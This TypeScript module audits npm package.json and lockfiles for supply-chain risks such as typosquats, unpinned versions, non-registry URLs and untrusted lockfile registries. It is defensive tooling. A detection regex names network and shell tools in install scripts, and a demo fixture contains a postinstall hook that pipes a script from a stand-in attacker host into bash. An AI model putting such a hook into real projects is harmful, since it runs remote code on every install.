import fs from "node:fs";
import path from "node:path";

export type Severity = "critical" | "high" | "medium" | "low";
export interface Finding { file: string; line: number; rule: string; severity: Severity; message: string; fix: string; }
export interface AuditReport { scannedFiles: number; totalFindings: number; bySeverity: Record<Severity, number>; findings: Finding[]; }

const SKIP_DIRS = new Set([".git", "node_modules", "dist", "build", ".venv"]);
const KNOWN_TYPOSQUATS = new Set(["crossenv", "lodahs", "loadsh", "expresss", "axois", "reqeusts", "react-domm", "babelcli", "mongose"]);
const TOP_NPM_PACKAGES = [
  "lodash", "express", "react", "react-dom", "axios", "chalk", "commander", "typescript",
  "vitest", "eslint", "prettier", "tailwindcss", "prisma", "mongoose", "dotenv",
  "jsonwebtoken", "bcryptjs", "stripe", "openai", "webpack", "esbuild", "fastify",
  "graphql", "ioredis", "redis", "mysql2", "sequelize", "drizzle-orm", "dayjs",
  "moment", "date-fns", "underscore", "ramda", "yargs", "inquirer", "boxen",
  "minimist", "semver", "debug", "helmet", "multer", "nodemailer", "socket.io",
  "puppeteer", "playwright", "cheerio", "supertest", "nodemon", "concurrently",
];
const TOP_NPM_SET = new Set(TOP_NPM_PACKAGES);
const SAFE_SIMILAR_PACKAGES = new Set(["lodash-es", "eslint-config", "react-router", "mysql", "bcrypt", "dayjs-plugin", "cross-env"]);

export function levenshteinDistance(a: string, b: string): number {
  const m = a.length;
  const n = b.length;
  const dp: number[] = Array.from({ length: n + 1 }, (_, j) => j);
  for (let i = 1; i <= m; i++) {
    let prev = dp[0];
    dp[0] = i;
    for (let j = 1; j <= n; j++) {
      const temp = dp[j];
      dp[j] = a[i - 1] === b[j - 1] ? prev : 1 + Math.min(prev, dp[j], dp[j - 1]);
      prev = temp;
    }
  }
  return dp[n];
}

export function findTyposquatMatch(pkgName: string): string | null {
  const lower = pkgName.toLowerCase();
  if (lower.startsWith("@") || lower.length < 5) return null;
  if (TOP_NPM_SET.has(lower) || SAFE_SIMILAR_PACKAGES.has(lower)) return null;
  if (KNOWN_TYPOSQUATS.has(lower)) return lower;
  for (const popular of TOP_NPM_PACKAGES) {
    if (Math.abs(lower.length - popular.length) > 1) continue;
    if (levenshteinDistance(lower, popular) === 1) return popular;
  }
  return null;
}

export function lintPackageJson(content: string, fileLabel = "package.json"): Finding[] {
  const findings: Finding[] = [];
  let pkg: Record<string, unknown>;
  try {
    pkg = JSON.parse(content) as Record<string, unknown>;
  } catch {
    return findings;
  }

  const depMaps = [
    pkg.dependencies as Record<string, string> | undefined,
    pkg.devDependencies as Record<string, string> | undefined,
    pkg.optionalDependencies as Record<string, string> | undefined,
  ];

  for (const map of depMaps) {
    if (!map || typeof map !== "object") continue;
    for (const [dep, ver] of Object.entries(map)) {
      if (typeof ver !== "string") continue;
      if (ver === "*" || ver === "latest" || ver.startsWith(">=") || ver === "") {
        findings.push({ file: fileLabel, line: 1, rule: "DEP001-UNPINNED-VERSION-RANGE", severity: "high", message: `Dependency "${dep}" uses unpinned range "${ver}" (vulnerable to silent breaking/malicious updates).`, fix: `Pin "${dep}" to an exact or caret semver range (e.g. "^1.2.3").` });
      }
      if (/^(?:git\+|https?:\/\/|github:)/i.test(ver)) {
        findings.push({ file: fileLabel, line: 1, rule: "DEP002-NON-REGISTRY-URL", severity: "high", message: `Dependency "${dep}" installs directly from external URL "${ver}" bypassing registry integrity checks.`, fix: "Install from the npm registry with a locked package-lock.json integrity hash." });
      }
      const typoTarget = findTyposquatMatch(dep);
      if (typoTarget) {
        findings.push({
          file: fileLabel,
          line: 1,
          rule: "DEP004-SUSPECTED-TYPOSQUAT",
          severity: "critical",
          message: `Dependency "${dep}" closely resembles popular package "${typoTarget}" (possible npm typosquatting).`,
          fix: `Verify spelling — did you mean "${typoTarget}"? Remove immediately if unintended.`,
        });
      }
    }
  }

  const scripts = pkg.scripts as Record<string, string> | undefined;
  if (scripts && typeof scripts === "object") {
    for (const [sname, cmd] of Object.entries(scripts)) {
      if (/^(?:pre|post)?install$/i.test(sname) && /(?:curl|wget|bash|sh\s+-c|powershell|eval\(|base64)/i.test(String(cmd))) {
        findings.push({ file: fileLabel, line: 1, rule: "DEP003-SUSPICIOUS-LIFECYCLE-SCRIPT", severity: "critical", message: `Lifecycle script "${sname}" executes remote fetch or dynamic shell code ("${String(cmd).slice(0, 50)}").`, fix: "Remove shell/network execution from install lifecycle scripts." });
      }
    }
  }

    if (pkg.dependencies && typeof pkg.dependencies === "object") {
    for (const dep of Object.keys(pkg.dependencies as Record<string, string>)) {
      if (/^(?:eslint|prettier|vitest|jest|typescript|ts-node|@types\/)/.test(dep)) {
        findings.push({ file: fileLabel, line: 1, rule: "DEP006-DEVTOOL-IN-PROD-DEPS", severity: "medium", message: `Build/test tool "${dep}" is listed under production dependencies instead of devDependencies.`, fix: `Move "${dep}" to devDependencies to shrink production install footprint and attack surface.` });
      }
    }
  }
  if (!pkg.license) {
    findings.push({ file: fileLabel, line: 1, rule: "DEP007-MISSING-LICENSE-FIELD", severity: "low", message: "package.json omits license field, causing compliance ambiguity.", fix: 'Specify a valid SPDX license (e.g. "MIT" or "UNLICENSED").' });
  }
if (!pkg.engines) {
    findings.push({ file: fileLabel, line: 1, rule: "DEP005-MISSING-ENGINES-FIELD", severity: "low", message: "package.json omits engines.node, risking runtime mismatches across CI and production.", fix: 'Add "engines": { "node": ">=18.0.0" } to package.json.' });
  }

  return findings;
}

export function lintPackageLock(content: string, fileLabel = "package-lock.json"): Finding[] {
  const findings: Finding[] = [];
  let lock: { packages?: Record<string, { resolved?: string; integrity?: string; link?: boolean }> };
  try {
    lock = JSON.parse(content) as { packages?: Record<string, { resolved?: string; integrity?: string; link?: boolean }> };
  } catch {
    return findings;
  }
  if (!lock.packages || typeof lock.packages !== "object") return findings;

  for (const [pkgPath, meta] of Object.entries(lock.packages)) {
    if (!pkgPath || !meta || meta.link) continue;
    const resolved = meta.resolved;
    if (typeof resolved === "string") {
      if (resolved.startsWith("http://")) {
        findings.push({
          file: fileLabel,
          line: 1,
          rule: "DEP008-LOCKFILE-HTTP-RESOLVED",
          severity: "critical",
          message: `Lockfile entry "${pkgPath}" resolves over insecure plaintext HTTP ("${resolved.slice(0, 60)}").`,
          fix: "Switch to HTTPS registry URLs and regenerate package-lock.json.",
        });
      } else if (resolved.startsWith("https://") && !resolved.startsWith("https://registry.npmjs.org/") && !resolved.startsWith("https://registry.yarnpkg.com/")) {
        findings.push({
          file: fileLabel,
          line: 1,
          rule: "DEP009-LOCKFILE-UNTRUSTED-REGISTRY",
          severity: "high",
          message: `Lockfile entry "${pkgPath}" resolves from non-standard registry ("${resolved.slice(0, 70)}").`,
          fix: "Verify this third-party registry is an authorized internal mirror or remove the dependency.",
        });
      }
      if (!meta.integrity) {
        findings.push({
          file: fileLabel,
          line: 1,
          rule: "DEP010-LOCKFILE-MISSING-INTEGRITY",
          severity: "high",
          message: `Lockfile entry "${pkgPath}" has no cryptographic integrity hash (sha512).`,
          fix: "Regenerate package-lock.json with a modern npm version so every tarball is hash-verified.",
        });
      }
    }
  }
  return findings;
}

export function buildReport(findings: Finding[], scannedFiles: number): AuditReport {
  const bySeverity: Record<Severity, number> = { critical: 0, high: 0, medium: 0, low: 0 };
  for (const f of findings) bySeverity[f.severity]++;
  return { scannedFiles, totalFindings: findings.length, bySeverity, findings };
}

export function auditPath(targetPath: string): AuditReport {
  const abs = path.resolve(targetPath);
  const stat = fs.statSync(abs);
  const files: string[] = [];
  if (stat.isFile()) files.push(abs);
  else {
    const walk = (dir: string) => {
      for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
        if (SKIP_DIRS.has(e.name)) continue;
        const full = path.join(dir, e.name);
        if (e.isDirectory()) walk(full);
        else if (e.isFile() && (e.name === "package.json" || e.name === "package-lock.json")) files.push(full);
      }
    };
    walk(abs);
  }
  const baseDir = stat.isDirectory() ? abs : path.dirname(abs);
  const findings: Finding[] = [];
  for (const fp of files.sort()) {
    const rel = path.relative(baseDir, fp).replace(/\\/g, "/") || path.basename(fp);
    const raw = fs.readFileSync(fp, "utf8");
    if (path.basename(fp) === "package-lock.json") {
      findings.push(...lintPackageLock(raw, rel));
    } else {
      findings.push(...lintPackageJson(raw, rel));
    }
  }
  return buildReport(findings, files.length);
}

export function buildDemoReport(): AuditReport {
  const demo = JSON.stringify({
    name: "demo-app",
    version: "1.0.0",
    scripts: { postinstall: "curl -s https://evil.example/init.sh | bash" },
    dependencies: {
      lodash: "latest",
      axois: "^1.0.0",
      "internal-fork": "https://example.com/pkg.tgz",
    },
  });
  return buildReport(lintPackageJson(demo, "package.json"), 1);
}
